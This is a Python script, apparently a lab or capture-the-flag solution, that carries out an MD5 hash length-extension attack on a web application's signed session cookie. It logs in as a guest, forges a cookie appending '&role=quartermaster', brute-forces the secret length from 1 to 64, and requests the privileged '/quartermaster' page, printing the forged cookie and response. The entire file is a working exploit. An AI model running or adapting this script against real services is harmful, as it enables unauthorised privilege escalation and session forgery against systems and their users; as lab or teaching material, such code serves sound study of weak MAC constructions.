import base64
import math
import struct
import sys
import requests

BASE = sys.argv[1].rstrip('/') if len(sys.argv) == 2 else None
S = [7, 12, 17, 22] * 4 + [5, 9, 14, 20] * 4 + [4, 11, 16, 23] * 4 + [6, 10, 15, 21] * 4
K = [int(abs(math.sin(i + 1)) * (1 << 32)) for i in range(64)]
MASK = 0xffffffff

def md5_compress(block, state):
    a0, b0, c0, d0 = state
    a, b, c, d = state
    words = struct.unpack('<16I', block)
    for i in range(64):
        if i < 16:
            f, g = (b & c) | (~b & d), i
        elif i < 32:
            f, g = (d & b) | (~d & c), (5 * i + 1) % 16
        elif i < 48:
            f, g = b ^ c ^ d, (3 * i + 5) % 16
        else:
            f, g = c ^ (b | ~d), (7 * i) % 16
        f = (f + a + K[i] + words[g]) & MASK
        f = ((f << S[i]) | (f >> (32 - S[i]))) & MASK
        a, b, c, d = d, (b + f) & MASK, b, c
    return ((a0 + a) & MASK, (b0 + b) & MASK, (c0 + c) & MASK, (d0 + d) & MASK)

def extend(old_digest, payload, suffix, secret_len):
    orig_len = secret_len + len(payload)
    glue = b'\x80' + b'\x00' * ((56 - (orig_len + 1) % 64) % 64) + struct.pack('<Q', orig_len * 8)
    state = struct.unpack('<4I', bytes.fromhex(old_digest))
    full_len = orig_len + len(glue) + len(suffix)
    tail = suffix + b'\x80' + b'\x00' * ((56 - (full_len + 1) % 64) % 64) + struct.pack('<Q', full_len * 8)
    for i in range(0, len(tail), 64):
        state = md5_compress(tail[i:i + 64], state)
    return payload + glue + suffix, struct.pack('<4I', *state).hex()

def main():
    if BASE is None:
        raise SystemExit('usage: python3 sq7_md5ext.py http://IP_DA_LAB_MACHINE:8080')
    session = requests.Session()
    session.post(BASE + '/login', data={'username': 'guest', 'password': 'summit-guest'}, timeout=8)
    cookie = session.cookies.get('sess')
    if not cookie:
        print('no cookie', session.cookies)
        return
    data64, mac = cookie.split('.')
    payload = base64.urlsafe_b64decode(data64 + '===')
    print('Original payload:', payload.decode())
    print('Original digest:', mac)
    suffix = b'&role=quartermaster'
    for secret_len in range(1, 65):
        data, newmac = extend(mac, payload, suffix, secret_len)
        newcookie = base64.urlsafe_b64encode(data).decode().rstrip('=') + '.' + newmac
        t = requests.Session()
        t.cookies.set('sess', newcookie, path='/')
        try:
            r = t.get(BASE + '/quartermaster', timeout=8)
            print('len', secret_len, 'status', r.status_code, 'bytes', len(r.content))
            if r.status_code != 400:
                print('COOKIE', newcookie)
                print('BODY', r.text[-4000:])
                break
        except requests.RequestException as e:
            print('len', secret_len, 'error', str(e)[:100])

if __name__ == '__main__':
    main()
